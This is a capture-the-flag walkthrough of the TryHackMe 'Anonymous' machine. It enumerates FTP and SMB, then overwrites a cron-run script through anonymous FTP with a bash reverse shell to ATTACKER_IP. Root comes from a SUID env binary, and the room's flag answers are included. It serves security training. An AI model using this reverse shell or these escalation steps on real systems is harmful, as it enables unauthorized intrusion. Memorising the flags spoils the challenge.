# Anonymous

![73 Anonymous](../assets/anonymous.jpg)

- **Room:** https://tryhackme.com/room/anonymous
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** Boot2root CTF — anonymous FTP, a writable scheduled script, and SUID privilege escalation on a beginner Linux machine
- **Creator:** Nameless0ne (credited in a walkthrough; not stated on the room page fetch)
- **Official description:** "Not the hacking group"

## Learning objectives

- Enumerate open ports and services with Nmap.
- Enumerate anonymous FTP and SMB shares.
- Recognise a writable script in a scheduled execution chain and abuse it for a reverse shell.
- Enumerate SUID binaries and abuse a misconfigured one to escalate to root.

## Tools used

Nmap (optionally RustScan first) for port and service enumeration, an FTP client for the anonymous login and for downloading/uploading files, `smbclient` (or `enum4linux`) for SMB share enumeration, Netcat as the reverse-shell listener, and standard Linux enumeration commands (`find` for SUID binaries) once on the box. GTFOBins is the reference for what a SUID binary can be made to do.

## Diagrams

### Attack chain

```mermaid
flowchart LR
    A[Nmap scan<br/>21 FTP, 22 SSH,<br/>139/445 SMB] --> B[Anonymous FTP login<br/>scripts/ is writable]
    B --> C[Download clean.sh,<br/>removed_files.log,<br/>to_do.txt]
    C --> D[Log keeps growing:<br/>clean.sh runs<br/>on a schedule]
    D --> E[Overwrite clean.sh<br/>with reverse shell<br/>via FTP put]
    E --> F[Shell as namelessone<br/>cat user.txt]
    F --> G[SUID /usr/bin/env<br/>env /bin/sh -p]
    G --> H[Root shell<br/>cat /root/root.txt]
```

*Diagram: the whole box is two misconfigurations chained — anonymous write access to a scheduled script gives the user shell, and a SUID `env` gives root. Diagram created for this writeup.*

### Why the scheduled script matters

```mermaid
flowchart TD
    A[scripts/clean.sh<br/>world-writable] --> B{Does anything<br/>execute it?}
    B -->|removed_files.log<br/>gains new entries| C[Yes — a scheduler<br/>runs it repeatedly]
    B -->|No evidence| D[Just a writable file,<br/>no code execution]
    C --> E[Whoever can write the file<br/>controls what runs]
    E --> F[Anonymous FTP put<br/>replaces the script body]
    F --> G[Next scheduled run executes<br/>attacker code as namelessone]
```

*Diagram: a writable file is only a foothold when something trusted executes it — here the growing log proves the schedule. Diagram created for this writeup.*

## Methodology

### 1. Enumeration

Start the target machine and scan it. A default-scripts plus version scan is enough; some solvers run RustScan first for speed and cross-check with Nmap:

```bash
nmap -sC -sV <TARGET_IP>
```

Four ports are open:

| Port | Service | Notes |
|------|---------|-------|
| 21/tcp | FTP | Anonymous login allowed; the `scripts/` directory is writable |
| 22/tcp | SSH | OpenSSH — no credentials yet, not the way in |
| 139/tcp | SMB | Samba |
| 445/tcp | SMB | Samba |

The FTP banner even names the eventual user account (NamelessOne's FTP server), and Nmap's `ftp-anon` script flags `scripts/` as writeable — that single detail defines the attack path.

**Answers: `4` open ports; port 21 is `ftp`; ports 139 and 445 are `smb`.**

### 2. Anonymous FTP

Log in with the username `anonymous` (any password, conventionally `anonymous`) and look around:

```bash
ftp <TARGET_IP>
# Name: anonymous
ftp> ls -la
ftp> cd scripts
ftp> ls -la
ftp> get clean.sh
ftp> get removed_files.log
ftp> get to_do.txt
```

The `scripts/` directory holds three files:

- `clean.sh` — a small cleanup script, world-writable (`-rwxr-xrwx`), that appends "Running cleanup script: nothing to delete" to `/var/ftp/scripts/removed_files.log` (its `tmp_files` variable is hardcoded to `0`, so it currently deletes nothing).
- `removed_files.log` — already full of repeated "nothing to delete" entries, and it keeps growing between checks. That is direct evidence `clean.sh` executes automatically and repeatedly, almost certainly from cron.
- `to_do.txt` — the admin's own note that anonymous login really needs disabling because it is not safe. It never got disabled.

So: anyone can write to a script that the system runs on a schedule as the local user. That is code execution waiting for a payload.

### 3. SMB enumeration (the quiz, not the exploit)

Enumerate the Samba shares with a null session:

```bash
smbclient -L //<TARGET_IP>/ -N
```

Alongside the default `print$` and `IPC$` shares there is a user share called `pics` ("My SMB Share Directory for Pics"). Connecting to it shows two images (`corgo2.jpg` and `puppos.jpeg`) — a rabbit hole as far as exploitation goes, but it answers the share question.

**Answer: the share is called `pics`.**

### 4. Foothold — overwrite the scheduled script

Start a Netcat listener, replace the body of your local `clean.sh` with a reverse shell (a bash one-liner works; a Python one-liner works too), then upload it back over FTP and wait for the next scheduled run:

```bash
nc -lvnp 4444
```

```bash
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

```bash
ftp <TARGET_IP>
# Name: anonymous
ftp> cd scripts
ftp> put clean.sh
```

Within about a minute the scheduler fires the script and the listener catches a shell as `namelessone` — no intermediate `www-data` hop, because the script runs under that user's own account. Stabilise the shell if you like (`python3 -c 'import pty; pty.spawn("/bin/bash")'`), then read the user flag from the home directory:

```bash
whoami
id
cat ~/user.txt
```

**Answer — `user.txt`: `90d6f992585815ff991e68748c414740`** (single-source value — verify in lab with `cat ~/user.txt`; see the verification note below).

### 5. Privilege escalation — SUID `env`

Hunt for SUID binaries, which run with their owner's privileges:

```bash
find / -perm -u=s -type f 2>/dev/null
```

Among the usual system binaries, `/usr/bin/env` stands out — it has no legitimate need for the SUID bit. `env` runs a program in a modified environment, and with SUID root it launches that program with root's effective UID. Per GTFOBins, give it a shell with `-p` so the shell does not drop the elevated privileges:

```bash
/usr/bin/env /bin/sh -p
id
whoami
cat /root/root.txt
```

Plain `env /bin/sh` is not enough — `id` still shows only uid 1000 because the shell drops privileges without `-p`. With `-p`, `id` shows `euid=0(root)` and `whoami` confirms root.

**Answer — `root.txt`: `4d930091c31a622a7ed10f27999af363`** (single-source value — verify in lab with `cat /root/root.txt`; see the verification note below).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Enumerate the machine. How many ports are open? | `4` |
| 1 | What service is running on port 21? | `ftp` |
| 1 | What service is running on ports 139 and 445? | `smb` |
| 1 | There's a share on the user's computer. What's it called? | `pics` |
| 1 | user.txt | `90d6f992585815ff991e68748c414740` — single-source, verify in lab: `cat ~/user.txt` as `namelessone` |
| 1 | root.txt | `4d930091c31a622a7ed10f27999af363` — single-source, verify in lab: `cat /root/root.txt` after `env /bin/sh -p` |

Note: 6 entries (1 task) — 4 enumeration answers and 2 flags, no checkbox questions. Verification: the official room page at the URL above confirms the title, the description "Not the hacking group", the beginner two-flag brief, and all six questions verbatim; difficulty Medium and duration 75 min are from Bharat's completed-list card for this room (verified 2026-12-12); the fetched room text does not state a creator. The four enumeration answers (`4`, `ftp`, `smb`, `pics`) and the full attack chain (anonymous FTP → writable scheduled `clean.sh` → shell as `namelessone` → SUID `/usr/bin/env` → root) agree across three independent walkthroughs. Caveats and conflicts: (1) Difficulty — two walkthroughs and the completed-list card say Medium; one walkthrough says Easy. (2) Duration 75 min is from the completed-list card; no walkthrough states it. (3) Both flag values are published by only one walkthrough; the others redact them, so treat the values above as single-source and verify in lab with the exact commands in the table. (4) Answer casing for the service questions varies by source (`ftp`/`smb` lowercase vs `FTP`/`SMB` uppercase); the table uses the lowercase forms, with uppercase as the fallback if a checker rejects them. (5) Minor version noise between walkthroughs (vsftpd reported as both 3.0.3 and 2.0.8) does not affect any answer. This room is the classic boot2root `anonymous` — not "Anonymous Playground" (`anonymousplayground`, Hard) and not "Anonforce".

## Key takeaways

- **Anonymous FTP plus write access is a shell** — especially when the writable directory holds files the system acts on automatically; the box's own `to_do.txt` identified the risk and it was never fixed.
- **A growing log proves a schedule** — repeated identical entries in `removed_files.log` showed `clean.sh` runs unattended, turning a writable file into reliable code execution.
- **Whoever writes a scheduled script owns its execution context** — scripts run by cron or any scheduler must be owned by the minimum necessary user with no group/world write access.
- **Audit SUID binaries against GTFOBins** — `find / -perm -u=s -type f` should never turn up general-purpose tools like `env`; one command (`env /bin/sh -p`) was the entire path to root.
- **`-p` preserves privilege** — without it the shell drops the effective UID and the SUID trick appears not to work; check `euid` in `id` output, not just `uid`.
- **Enumeration answers are not always the exploit path** — the SMB `pics` share answered a question but was a rabbit hole; the foothold was FTP all along.

## Sources

- Official room: https://tryhackme.com/room/anonymous
